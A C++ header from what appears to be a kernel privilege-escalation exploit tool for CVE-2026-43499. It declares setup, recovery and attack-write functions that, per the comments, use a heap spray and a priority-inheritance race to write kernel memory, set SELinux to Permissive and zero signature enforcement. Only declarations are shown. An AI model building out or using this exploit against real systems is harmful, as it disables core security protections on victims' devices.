#ifndef LSPRIVILEGE_CVE2026_43499_BACKEND_HPP
#define LSPRIVILEGE_CVE2026_43499_BACKEND_HPP

#include "memory/payload_builder.h"
#include "profile/model.h"
#include "session/exploit_session.hpp"
#include "session/stage_types.hpp"
#include "support/status.hpp"

namespace lsprivilege::session::backend {
    struct Cve2026_43499Policy final {
        /* setup + one-shot stage selected by RuntimeConfig::run_mode:
         *   W1Only   -> one multicast W1 write (SELinux Permissive) then exit
         *   ZeroOnly -> one multicast zero write to sig_enforce then exit */
        [[nodiscard]] static StageResult run_recover(
                ExploitSession &session,
                const profile::kernel_offsets &decoded);

        /* One multicast route write: heap spray + PI race. */
        [[nodiscard]] static Status attack_write(
                ExploitSession &session,
                const memory::WriteRequest &request,
                const char *desc);

        [[nodiscard]] static StageResult run_setup(
                ExploitSession &session,
                const profile::kernel_offsets &decoded);
    };
}

#endif
